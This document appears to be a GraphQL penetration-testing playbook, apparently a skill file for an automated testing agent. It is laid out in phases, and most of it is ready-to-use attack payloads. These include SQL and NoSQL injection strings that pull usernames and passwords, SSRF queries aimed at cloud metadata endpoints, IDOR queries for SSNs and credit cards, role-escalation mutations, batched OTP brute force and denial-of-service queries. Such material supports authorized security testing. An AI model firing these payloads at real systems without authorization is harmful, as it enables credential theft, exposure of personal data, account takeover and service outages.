# GraphQL Security Testing

## Trigger
Load when target exposes a GraphQL endpoint (`/graphql`, `/api/graphql`, `/v1/graphql`, headers `Content-Type: application/json` with `query` key).

## Phase 1 — Discovery & Introspection
```
# Introspection query — reveals full schema
{"query":"{__schema{types{name fields{name args{name type{name kind ofType{name kind}}}}}}}"}

# If introspection blocked, try field suggestion probing:
{"query":"{__type(name:\"Query\"){fields{name}}}"}

# Batching probe — multiple operations in one request
[{"query":"{me{id}}"},{"query":"{users{id email}}"}]
```

## Phase 2 — Injection Points
### SQL Injection via GraphQL args
```graphql
{ user(id: "1 OR 1=1--") { email } }
{ search(term: "' UNION SELECT username,password FROM users--") { results } }
```

### SSTI via input fields
```graphql
mutation { updateBio(bio: "{{7*7}}") { success } }
```

### SSRF via URL-accepting fields
```graphql
mutation { importFeed(url: "http://169.254.169.254/latest/meta-data/") { data } }
```

## Phase 3 — Authorization Flaws (IDOR / BOLA)
```graphql
# Try accessing other users' data by changing ID
{ user(id: 2) { email phoneNumber ssn } }
{ order(id: "ORD-99999") { creditCard address } }

# Horizontal privilege escalation via mutations
mutation { deleteUser(id: 2) { success } }
mutation { updateUserRole(userId: 2, role: "admin") { success } }
```

## Phase 4 — Batching Attacks (Rate Limit Bypass)
```json
# Brute-force OTP via batched mutations
[
  {"query":"mutation{login(otp:\"0000\"){token}}"},
  {"query":"mutation{login(otp:\"0001\"){token}}"},
  ...repeat 9999 times...
]

# Account enumeration via batched queries
[
  {"query":"{userExists(email:\"a@test.com\")}"},
  {"query":"{userExists(email:\"b@test.com\")}"}
]
```

## Phase 5 — Denial of Service
```graphql
# Deep nesting attack
{ user { friends { friends { friends { friends { friends { id } } } } } } }

# Circular fragment DoS
fragment A on User { ...B } fragment B on User { ...A } { me { ...A } }

# Field duplication
{ me { id id id id id id id id id id id id id id id id id id id id } }
```

## Phase 6 — Information Disclosure
```graphql
# Error message leakage
{ __typename }  # Always works — reveals API is GraphQL
{ nonExistentField }  # Triggers detailed error with schema hints

# Dev introspection endpoints often left open
/__graphql  /graphiql  /playground  /altair  /graphql-explorer
```

## Verification Gates
1. Introspection → document every type, field, mutation
2. For each mutation: test without auth, with other user's token, with admin-only fields
3. Batching: confirm rate limits don't apply to batched requests
4. Run graphql-cop and graphqlmap if available

## Severity Matrix
| Finding | Typical Severity |
|---|---|
| Introspection enabled in production | Low–Medium |
| BOLA via ID manipulation | High |
| Batching rate-limit bypass on auth | Critical |
| SQL/NoSQL injection via args | Critical |
| Subscription data leak | Medium–High |

## Payloads Reference
- NoSQL: `{"$gt":""}`, `{"$where":"sleep(5000)"}` 
- SSRF targets: `http://169.254.169.254/`, `http://metadata.google.internal/`
- Timing: use `sleep()`, `WAITFOR DELAY`, `pg_sleep()`
